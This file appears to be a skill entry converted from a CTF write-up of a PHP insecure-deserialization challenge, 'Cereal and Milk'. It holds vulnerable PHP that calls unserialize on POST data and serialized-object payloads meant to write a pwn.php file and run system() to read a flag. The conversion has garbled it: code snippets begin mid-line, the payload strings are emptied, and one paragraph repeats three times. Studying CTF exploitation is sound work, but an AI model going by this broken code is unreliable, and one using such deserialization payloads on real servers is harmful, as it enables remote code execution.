---
id: challenge-cereal-and-milk-6cae37
name: Cereal and Milk
description: In index.php: So what do we actually have to do? Create a serialized object, input that and get code execution. Don't believe me? You'll see.
category: pwn
triggers: [cereal and milk, general, unknown, cereal, milk]
tools: [file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: xnomas-nahamcon-2021-writeups-9e650bdce02f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Cereal and Milk

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `xnomas-nahamcon-2021-writeups-9e650bdce02f.json` (`TECH-7927C9CE736A14CB`)
**Source validation:** `imported`

## When to use

- Cereal and Milk
- general
- Unknown

## Steps

### 1. Looking at the source code

In index.php: So what do we actually have to do? Create a serialized object, input that and get code execution. Don't believe me? You'll see.

```bash
Coming soon.";
       # echo print_r($output);
        
    }

    public function cereal_and_milk()
    {
     echo $this->cereal . " is the best cereal btw.";   
    }

}

$input = $_POST['serdata'];
$output = unserialize($input);

$app = new CerealAndMilk;
$app -> cereal_and_milk($output);

?>
```

### 2. Looking at the source code (command 2)

In index.php: So what do we actually have to do? Create a serialized object, input that and get code execution. Don't believe me? You'll see.

```bash
logs , "a");
            fwrite($request_log, $this->request);
            fwrite($request_log, "\r\n");
            fclose($request_log);
        }
}

?>
```

### 3. Payload

The payload may be generated using php code: log.php Great! That one directory looks strange, just change the system() command to cat ndwbr7pVKNCrhs-CerealnMilk/flag.txt and here we go!: The payload O:13:"CerealAndMilk":3:{s:3:"log";a:2:{i:0;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}i:1;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}}s:6:"cereal";a:2:{i:0;s:8:"Frosties";i:1;s:8:"Frosties";}s:4:"milk";a:2:{i:0;s:4:"full";i:1;s:4:"full";} Amazing! We have the flag

```bash
logs = "pwn.php";
		$this->request = "";
		$this->cereal = "Frosties";
		$this->milk = "full";
	}

}

$cer = new CerealAndMilk();
echo serialize($cer);
echo "\n";
?>
```

### 4. Payload (command 2)

The payload may be generated using php code: log.php Great! That one directory looks strange, just change the system() command to cat ndwbr7pVKNCrhs-CerealnMilk/flag.txt and here we go!: The payload O:13:"CerealAndMilk":3:{s:3:"log";a:2:{i:0;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}i:1;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}}s:6:"cereal";a:2:{i:0;s:8:"Frosties";i:1;s:8:"Frosties";}s:4:"milk";a:2:{i:0;s:4:"full";i:1;s:4:"full";} Amazing! We have the flag

```bash
logs='pwn.php';
        $this->request='';
    }

    public function __destruct()
        {
            $request_log = fopen($this->logs , "a");
            fwrite($request_log, $this->request);
            fwrite($request_log, "\r\n");
            fclose($request_log);
        }
}

?>
```

### 5. Payload (command 3)

The payload may be generated using php code: log.php Great! That one directory looks strange, just change the system() command to cat ndwbr7pVKNCrhs-CerealnMilk/flag.txt and here we go!: The payload O:13:"CerealAndMilk":3:{s:3:"log";a:2:{i:0;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}i:1;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}}s:6:"cereal";a:2:{i:0;s:8:"Frosties";i:1;s:8:"Frosties";}s:4:"milk";a:2:{i:0;s:4:"full";i:1;s:4:"full";} Amazing! We have the flag

```bash
log[0] = new log();
        $this->cereal[0] = 'Frosties';
        $this->milk[0] = 'full';
        $this->log[1] = new log();
        $this->cereal[1] = 'Frosties';
        $this->milk[1] = 'full';
    }

}

$cer = new CerealAndMilk();
echo serialize($cer);
echo "\n";

?>
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
